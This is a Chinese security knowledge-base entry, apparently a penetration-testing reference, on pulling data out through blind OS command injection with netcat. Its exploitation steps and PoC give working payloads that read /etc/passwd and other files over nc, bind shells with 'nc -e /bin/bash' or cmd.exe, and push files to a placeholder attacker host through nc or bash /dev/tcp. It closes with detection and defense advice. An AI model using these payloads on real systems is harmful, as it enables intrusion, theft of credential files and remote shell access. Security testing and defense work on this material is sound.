---
id: web-generic-command-injection-blind-exfil-netcat
title: 盲命令注入用 netcat 外带：靶机 nc -l -p < file 监听推送（Windows type file | nc -L -p），并可 nc -e 反连 shell
type: scenario
domain: web
path: web/generic
technique: blind-command-injection-netcat-exfil
tags:
- command-injection
- blind
- exfiltration
- netcat
- nc
- reverse-shell
- linux
- windows
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1340
  verified_at: '2026-12-17T01:26:43+08:00'
  notes: V1340 已对照原文全文与 17 张截图核对：nc -l -p < file（图03 ncat 连接收到 passwd）、Windows type file | nc -L -p、nc -e 反连命令均与原文一致；已移除指向未落库草稿的失效链接；原文未给受影响版本。未实机复现。
url: /docs/web/generic/web-generic-command-injection-blind-exfil-netcat/
draft: false
kb_aliases:
- 盲注 nc 外带
- netcat 数据外带
- nc -l -p 重定向文件
- nc -e 反弹 shell
---

## 一句话结论

盲 OS 命令注入拿不到回显时，若目标有 netcat，可让靶机起监听并把文件重定向进 nc 推给攻击者（Linux：`nc -l -p {port} < {file}`；Windows：`type {file} | nc -L -p {port}`，攻击者再连靶机端口接收）；也可用 `nc -l -p 9090 -e /bin/bash`（或 `-e cmd.exe`）直接反连 shell。

## 原理

- 盲命令注入的 stdout 进不了 HTTP 响应，需要一条独立出站连接把数据带出。netcat 能在 TCP/UDP 上读写数据：把文件重定向到 nc 的标准输入（或管道 `|`），nc 会通过一条 TCP 连接把字节流送给对端。
- 两种方向：①**靶机监听、攻击者拉取**——`nc -l -p {port} < {file}`，攻击者 `nc {target} {port}` 连接后收到文件；②**靶机主动推送**——攻击者监听，靶机 `cat file | nc {attacker} {port}`。
- 支持 `-e` 的 nc 变体还能把程序绑定到连接上形成反弹 shell（Windows `nc -L -p 9090 -e cmd.exe`，*nix `nc -l -p 9090 -e /bin/bash`）。
- 前提是注入点能执行 shell 管道/重定向（`|`、`<`），且网络方向可达（防火墙/NAT 允许）。

## 触发条件

- 存在盲 OS 命令注入，可拼接多条命令并使用管道/重定向。
- 目标系统有 nc / netcat / ncat 之一（Linux、Windows 均可）。
- 攻击者能连靶机监听端口，或靶机能回连攻击者端口。

## 利用步骤

1. 确认命令注入可拼接多条命令（如用 `sleep 5` 做时间盲测）。
2. Linux 靶机监听推送：注入 `nc -l -p {port} < /etc/passwd`，攻击者执行 `nc {target_ip} {port}` 接收。
3. Windows 靶机：注入 `type C:\path\file | nc -L -p {port}`，攻击者 `nc {target_ip} {port}` 接收。
4. 需要交互时：注入 `nc -l -p 9090 -e /bin/bash`（或 `cmd.exe`），攻击者 `nc {target_ip} 9090`。
5. 只能出站时：攻击者先 `nc -l -p {port}`，靶机注入 `cat {file} | nc {attacker_ip} {port}`。

## PoC

```text
# Linux：靶机监听，攻击者拉取
注入参数：127.0.0.1; nc -l -p 12345 < /etc/passwd
攻击机：  ncat 192.168.10.1 12345

# Windows：type | nc -L -p
C:\> type secret.txt | nc -L -p 12345

# 反弹 shell
nc -L -p 9090 -e cmd.exe      (Windows)
nc -l -p 9090 -e /bin/bash    (*nix)
```

说明：仅用于授权测试；未对真实站点执行。

## 变体与关联

- 变体：`ncat`、`socat TCP-LISTEN:port < file`；无 nc 时用 bash 的 `/dev/tcp`（`bash -c 'cat file > /dev/tcp/attacker/port'`）。
- 关联：[[web-generic-command-injection-blind-exfil-telnet]]（telnet 重定向外带）、[[web-generic-command-injection-blind-exfil-wget]]（HTTP 外带）、[[web-generic-command-injection-blind-exfil-icmp-ping-p]]。
- 边界：现代 OpenBSD netcat 默认无 `-e`；Windows 默认不带 nc，需要目标装有第三方 nc 或改用其他通道。

## 检测与防御

- 检测：Web 进程派生 nc/socat 子进程、出现非预期监听端口、向外网陌生 IP:port 的连接；命令行含 `nc -l`、`nc -e`、`| nc`。
- 防御：用参数化 API 而非 shell；出站 egress ACL 限制业务主机外连；最小化安装，移除 nc/socat 等工具。
